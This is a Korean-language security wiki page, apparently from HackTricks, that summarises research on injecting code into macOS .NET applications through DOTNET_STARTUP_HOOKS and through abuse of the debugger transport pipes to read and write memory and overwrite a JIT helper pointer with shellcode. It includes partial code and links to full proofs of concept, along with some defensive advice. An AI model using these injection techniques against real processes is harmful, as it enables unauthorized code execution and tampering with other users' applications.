# <span class="translation-source-anchor" id="macos-net-applications-injection"></span>macOS .NET 애플리케이션 인젝션

{{#include ../../../banners/hacktricks-training.md}}

**이 내용은 게시물 [https://blog.xpnsec.com/macos-injection-via-third-party-frameworks/](https://blog.xpnsec.com/macos-injection-via-third-party-frameworks/)의 요약입니다. 자세한 내용은 게시물을 확인하세요!**<sup>[[1]](#references)</sup>

## `DOTNET_STARTUP_HOOKS`

.NET Core 3.0 이상에서는 `DOTNET_STARTUP_HOOKS` 환경 변수를 지원합니다. 각 경로는 전역 `StartupHook` 형식과 `public static void Initialize()` 메서드를 포함하는 관리형 어셈블리를 가리켜야 합니다. 호스트는 어셈블리를 로드하고 애플리케이션의 `Main` 진입점이 실행되기 전에 초기화 메서드를 동기식으로 호출합니다. 따라서 환경을 제어하고 읽을 수 있는 DLL을 확보하면 메인 실행 전 코드 실행이 가능합니다.<sup>[[2]](#references)</sup>

```csharp
// StartupHook.cs — compile as a class-library assembly.
using System.IO;

internal class StartupHook
{
    public static void Initialize()
    {
        File.WriteAllText("/tmp/dotnet-startup-hook-executed", "executed\n");
    }
}
```

```bash
dotnet new classlib -n StartupHookPayload -f net8.0
cp StartupHook.cs StartupHookPayload/Class1.cs
dotnet build StartupHookPayload -c Release

DOTNET_STARTUP_HOOKS="$PWD/StartupHookPayload/bin/Release/net8.0/StartupHookPayload.dll" \
  dotnet /path/to/TargetApplication.dll
```

후크 어셈블리는 애플리케이션의 런타임 및 종속성과 호환되어야 합니다. 디렉터리 구분 기호가 포함된 상대 경로는 거부됩니다. 절대 경로나 기본 로드 컨텍스트에서 확인할 수 있는 어셈블리 이름을 사용하세요. 트리밍된 애플리케이션에서는 시작 후크가 기본적으로 비활성화되며, 사용자 지정 네이티브 호스트는 환경을 상속하는 대신 런타임 속성을 직접 지정할 수 있습니다.<sup>[[2]](#references)</sup>

방어용 실행기는 `DOTNET_STARTUP_HOOKS`를 지우고, 애플리케이션 및 공유 어셈블리 경로에 신뢰할 수 없는 사용자가 쓰지 못하도록 차단해야 합니다. 또한 독립 실행형 배포와 트리밍된 배포를 각각 별도로 테스트해야 합니다.

## .NET Core 디버깅 <a href="#net-core-debugging" id="net-core-debugging"></a>

### <span class="translation-source-anchor" id="establishing-a-debugging-session"></span>**디버깅 세션 설정** <a href="#net-core-debugging" id="net-core-debugging"></a>

.NET에서 디버거와 디버기 간 통신 처리는 [**dbgtransportsession.cpp**](https://github.com/dotnet/runtime/blob/0633ecfb79a3b2f1e4c098d1dd0166bc1ae41739/src/coreclr/debug/shared/dbgtransportsession.cpp)에서 담당합니다. 이 구성 요소는 .NET 프로세스마다 명명된 파이프 두 개를 설정합니다. 자세한 내용은 [dbgtransportsession.cpp#L127](https://github.com/dotnet/runtime/blob/0633ecfb79a3b2f1e4c098d1dd0166bc1ae41739/src/coreclr/debug/shared/dbgtransportsession.cpp#L127)을 참조하세요. 이 파이프는 [twowaypipe.cpp#L27](https://github.com/dotnet/runtime/blob/0633ecfb79a3b2f1e4c098d1dd0166bc1ae41739/src/coreclr/debug/debug-pal/unix/twowaypipe.cpp#L27)에서 생성됩니다. 이 파이프의 접미사는 **`-in`** 및 **`-out`** 입니다.

사용자의 **`$TMPDIR`** 을 살펴보면 .NET 애플리케이션 디버깅에 사용할 수 있는 FIFO를 찾을 수 있습니다.

[**DbgTransportSession::TransportWorker**](https://github.com/dotnet/runtime/blob/0633ecfb79a3b2f1e4c098d1dd0166bc1ae41739/src/coreclr/debug/shared/dbgtransportsession.cpp#L1259)는 디버거로부터의 통신을 관리합니다. 새 디버깅 세션을 시작하려면 디버거가 `out` 파이프를 통해 메시지를 보내야 합니다. 메시지는 .NET 소스 코드에 자세히 설명된 `MessageHeader` 구조체로 시작합니다:

```c
struct MessageHeader {
    MessageType   m_eType;        // Message type
    DWORD         m_cbDataBlock;  // Size of following data block (can be zero)
    DWORD         m_dwId;         // Message ID from sender
    DWORD         m_dwReplyId;    // Reply-to Message ID
    DWORD         m_dwLastSeenId; // Last seen Message ID by sender
    DWORD         m_dwReserved;   // Reserved for future (initialize to zero)
        union {
            struct {
                DWORD         m_dwMajorVersion;   // Requested/accepted protocol version
                DWORD         m_dwMinorVersion;
            } VersionInfo;
          ...
        } TypeSpecificData;
    BYTE          m_sMustBeZero[8];
}
```

새 세션을 요청하려면 이 구조체를 다음과 같이 채웁니다. 메시지 유형은 `MT_SessionRequest`로, 프로토콜 버전은 현재 버전으로 설정합니다:

```c
static const DWORD kCurrentMajorVersion = 2;
static const DWORD kCurrentMinorVersion = 0;

// Configure the message type and version
sSendHeader.m_eType = MT_SessionRequest;
sSendHeader.TypeSpecificData.VersionInfo.m_dwMajorVersion = kCurrentMajorVersion;
sSendHeader.TypeSpecificData.VersionInfo.m_dwMinorVersion = kCurrentMinorVersion;
sSendHeader.m_cbDataBlock = sizeof(SessionRequestData);
```

그런 다음 `write` 시스템 호출을 사용해 이 헤더를 대상에 보내고, 세션의 GUID를 담은 `sessionRequestData` 구조체를 이어서 전송합니다:

```c
write(wr, &sSendHeader, sizeof(MessageHeader));
memset(&sDataBlock.m_sSessionID, 9, sizeof(SessionRequestData));
write(wr, &sDataBlock, sizeof(SessionRequestData));
```

`out` 파이프에서 읽기 작업을 수행하면 디버깅 세션 설정의 성공 또는 실패를 확인할 수 있습니다:

```c
read(rd, &sReceiveHeader, sizeof(MessageHeader));
```

## <span class="translation-source-anchor" id="reading-memory"></span>메모리 읽기

디버깅 세션이 설정되면 [`MT_ReadMemory`](https://github.com/dotnet/runtime/blob/f3a45a91441cf938765bafc795cbf4885cad8800/src/coreclr/src/debug/shared/dbgtransportsession.cpp#L1896) 메시지 유형을 사용해 메모리를 읽을 수 있습니다. readMemory 함수에는 읽기 요청을 보내고 응답을 가져오는 데 필요한 단계가 자세히 설명되어 있습니다:

```c
bool readMemory(void *addr, int len, unsigned char **output) {
// Allocation and initialization
...
// Write header and read response
...
// Read the memory from the debuggee
...
return true;
}
```

개념 증명(POC) 전체는 [여기](https://gist.github.com/xpn/95eefc14918998853f6e0ab48d9f7b0b)에서 확인할 수 있습니다.

## <span class="translation-source-anchor" id="writing-memory"></span>메모리 쓰기

마찬가지로 `writeMemory` 함수를 사용해 메모리에 쓸 수 있습니다. 이 과정에서는 메시지 유형을 `MT_WriteMemory`로 설정하고, 데이터의 주소와 길이를 지정한 다음 데이터를 전송합니다:

```c
bool writeMemory(void *addr, int len, unsigned char *input) {
// Increment IDs, set message type, and specify memory location
...
// Write header and data, then read the response
...
// Confirm memory write was successful
...
return true;
}
```

관련 POC는 [여기](https://gist.github.com/xpn/7c3040a7398808747e158a25745380a5)에서 확인할 수 있습니다.

## .NET Core 코드 실행 <a href="#net-core-code-execution" id="net-core-code-execution"></a>

코드를 실행하려면 rwx 권한이 있는 메모리 영역을 찾아야 하며, vmmap -pages를 사용하면 됩니다:

```bash
vmmap -pages [pid]
vmmap -pages 35829 | grep "rwx/rwx"
```

함수 포인터를 덮어쓸 위치를 찾아야 합니다. .NET Core에서는 **동적 함수 테이블(DFT)** 을 대상으로 지정할 수 있습니다. [`jithelpers.h`](https://github.com/dotnet/runtime/blob/6072e4d3a7a2a1493f514cdf4be75a3d56580e84/src/coreclr/src/inc/jithelpers.h)에 자세히 설명된 이 테이블은 런타임에서 JIT 컴파일 도우미 함수에 사용됩니다.

x64 시스템에서는 시그니처 검색을 사용해 `libcorclr.dll`에서 `_hlpDynamicFuncTable` 기호에 대한 참조를 찾을 수 있습니다.

디버거 함수 `MT_GetDCB`는 도우미 함수의 주소인 `m_helperRemoteStartAddr`를 비롯해 유용한 정보를 제공합니다. 이 주소는 프로세스 메모리에서 `libcorclr.dll`의 위치를 가리킵니다. 그런 다음 이 주소를 사용해 DFT 검색을 시작하고 함수 포인터를 셸코드의 주소로 덮어씁니다.

PowerShell에 삽입하는 전체 POC 코드는 [여기](https://gist.github.com/xpn/b427998c8b3924ab1d63c89d273734b6)에서 확인할 수 있습니다.

## <span class="translation-source-anchor" id="references"></span>참고 자료

- [1] [Adam Chester (xpnsec) - 타사 프레임워크를 통한 macOS 인젝션](https://blog.xpnsec.com/macos-injection-via-third-party-frameworks/)
- [2] [.NET 런타임 호스트 시작 후크 설계](https://github.com/dotnet/runtime/blob/main/docs/design/features/host-startup-hook.md)

{{#include ../../../banners/hacktricks-training.md}}
